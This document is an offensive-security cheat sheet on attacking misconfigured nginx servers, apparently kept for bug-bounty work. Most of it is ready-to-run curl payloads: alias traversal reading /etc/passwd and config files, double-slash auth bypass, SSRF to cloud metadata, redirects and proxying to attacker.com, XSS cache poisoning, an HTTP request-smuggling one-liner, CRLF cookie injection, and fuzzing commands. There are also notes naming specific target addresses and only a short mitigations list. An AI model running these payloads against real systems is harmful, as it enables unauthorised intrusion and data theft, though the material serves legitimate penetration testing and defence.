# Nginx Misconfiguration & Attacks

## Overview

Nginx itself is robust; almost all nginx-related vulnerabilities come from misconfiguration. The attack surface lives in `nginx.conf` and per-site `server` blocks: path matching quirks, header pass-through bugs, alias traversal, off-by-slash, SSRF via proxy_pass, and resolver-driven request smuggling.

## Fingerprinting

```bash
# Version + modules
curl -sI https://target | grep -i 'server'
curl -s https://target/nonexistent | grep -E 'nginx|version'

# Try forcing 4xx with crafted requests
curl -s -X PURGE https://target/
curl -s "https://target/%c0%2e%c0%2e/"

# Module fingerprinting via nuclei
nuclei -u https://target -t http/technologies/nginx-version.yaml
```

## Off-by-Slash / Alias Traversal

The classic. When `alias` is used with a `location` that doesn't end with `/`, you can traverse out of the aliased directory.

```nginx
# VULNERABLE
location /static {
    alias /var/www/static/;
}
```

```bash
# Path traversal works because location lacks trailing slash
curl https://target/static../etc/passwd
# Resolves to: /var/www/static/../etc/passwd → /var/www/etc/passwd
# Or, more useful:
curl https://target/static../config/database.yml
```

```nginx
# SAFE
location /static/ {
    alias /var/www/static/;
}
```

Detection: try `/<location>../` for every static location. `dirsearch` and `feroxbuster` won't find this — try manually based on observed static paths.

## `merge_slashes off` + Path Confusion

When merge_slashes is off (or upstream interprets paths differently), double slashes can bypass auth.

```bash
# Auth on /admin, but proxy passes /admin/ to backend literally
curl https://target//admin/users     # double slash
curl https://target/admin//users
curl https://target/./admin/users
curl https://target/admin/./users
```

## proxy_pass URL Manipulation

```nginx
# VULNERABLE — variable in proxy_pass enables full URL control
location /api/ {
    proxy_pass $upstream$uri;
}
```

```bash
# Smuggle full URL via the variable resolution
curl "https://target/api/@attacker.com/x"   # might proxy to attacker.com
```

```nginx
# Trailing slash absent — appends raw URI to upstream
location /proxy/ {
    proxy_pass http://internal;     # ⚠ no trailing slash on upstream
}
# Request /proxy/../admin → upstream sees /admin
```

## Header Smuggling via Underscores

By default, nginx **discards headers with underscores** (`X_Forwarded_For`). Apps that manually parse `X_Forwarded_For` (instead of `X-Forwarded-For`) can be bypassed if a downstream proxy forwards both forms.

```bash
# Most apps see X-Forwarded-For; some custom auth checks X_Forwarded_For
curl -H "X-Forwarded-For: 1.2.3.4" -H "X_Forwarded_For: 127.0.0.1" https://target/
```

`underscores_in_headers on` flips this.

## SSRF via Resolver

```nginx
location /img/ {
    resolver 8.8.8.8;
    proxy_pass http://$arg_url;
}
```

```bash
# Direct SSRF via query param
curl "https://target/img/?url=169.254.169.254/latest/meta-data/"
curl "https://target/img/?url=internal-service.local/admin"
```

Look for any `proxy_pass` containing `$arg_*`, `$http_*`, `$cookie_*`, or `$uri` (rare but devastating).

## Open Redirect via Variable Injection

```nginx
return 302 https://$host/dashboard;
```

If `$host` is taken from the Host header without validation:
```bash
curl -H "Host: attacker.com" https://target/login   # 302 → https://attacker.com/dashboard
```

## Cache Poisoning

```bash
# Param ignored in cache key but reflected in response
curl https://target/?utm_source=<script>alert(1)</script>     # cache miss
curl https://target/?utm_source=normal                        # cache hit poisoned

# Web Cache Deception (WCD) — append static-looking suffix
curl https://target/profile/me                                 # auth'd dynamic page
curl https://target/profile/me/x.css                           # cached → shows your data to next requester
curl https://target/profile/me;x.css                           # semicolon variant
curl https://target/profile/me%2Fx.css                         # encoded slash
```

## Server-Side Request Smuggling (mismatched parsing)

When nginx is the front-end and a more permissive server is behind it:

```bash
# CL.TE — nginx uses Content-Length, backend uses Transfer-Encoding
echo -ne 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGPOST / HTTP/1.1\r\nFoo: x' | openssl s_client -connect target:443 -quiet

# TE.CL — opposite
# Use Burp Repeater "Smuggler" extension or smuggler.py for systematic testing
```

## Underscores / Off-by-One in `location` Matching

```nginx
location ~ \.php$ {
    fastcgi_pass backend;
}
```

Bypasses when path has metadata appended:
```bash
curl https://target/shell.php/x.txt          # may still be sent to FastCGI
curl https://target/uploaded.png/.php        # if .php suffix matters
curl https://target/shell.php%00.jpg         # null byte (rare in modern stacks)
curl https://target/shell.php%20.jpg
```

## CRLF Injection in `add_header` / `return`

```nginx
add_header X-User $arg_user;
```

```bash
curl "https://target/?user=admin%0d%0aSet-Cookie:%20session=hijacked"
# Rare nowadays — modern nginx blocks CR/LF in headers, but worth one probe
```

## Information Leak Endpoints to Try

```bash
# Status page (when stub_status enabled)
curl https://target/nginx_status
curl https://target/server-status

# Default error pages with version
curl https://target/nonexistent

# Backup configs left in webroot
for f in nginx.conf nginx.conf.bak default.conf .nginx.swp; do
  curl -sI "https://target/$f"
done

# /etc/nginx/ exposed via misconfig (rare but happens)
curl https://target/etc/nginx/nginx.conf
```

## Active Research Notes

For the user's nginx 1.29.6 bounty research:

- **Targets**: 192.0.2.10:8256 (HTTP), :8257 (HTTPS), :8258 (echo backend)
- **Toolkit angles**:
  - Custom `location` regex anchoring bugs (`location ~ \.php$` vs `~ \.php`)
  - HTTP/2 + HTTP/3 frame handling (CVE-2024-7347 was a recent example)
  - Resolver behavior in `proxy_pass` with `$variable`
  - rate-limiting bypass via header tricks (covered above)
- **High-value primitives**: anything that lets you reach the echo backend (8258) without going through declared routes is novel

## Tooling

```bash
# Specific scanner
nuclei -u https://target -t http/cves/ -t http/exposures/ -t http/misconfiguration/

# Wordlist for nginx-specific paths
ffuf -u https://target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -e .conf,.bak,.swp,.old

# Path traversal fuzzer
dotdotpwn -m http -h target -x 80 -d 8

# Cache poisoning lab
# Param miner (Burp) — there's no great CLI equivalent, use Burp manually
```

## Mitigations Reference (blue-side writeups)

- `location` blocks always end with `/` when using `alias`
- No `$variable` in `proxy_pass` host part
- `server_name` matches strict; never trust Host header for redirects
- `add_header X-Frame-Options DENY always;`
- `if ($http_host !~ ^(allowed1|allowed2)$) { return 444; }`
- Disable `stub_status` on public listeners
- `client_max_body_size`, `large_client_header_buffers` tuned

## References

- nginx alias misconfig (Detectify): https://blog.detectify.com/2020/11/10/common-nginx-misconfigurations/
- HackTricks nginx: https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/nginx
- nginx CVE list: https://nginx.org/en/security_advisories.html
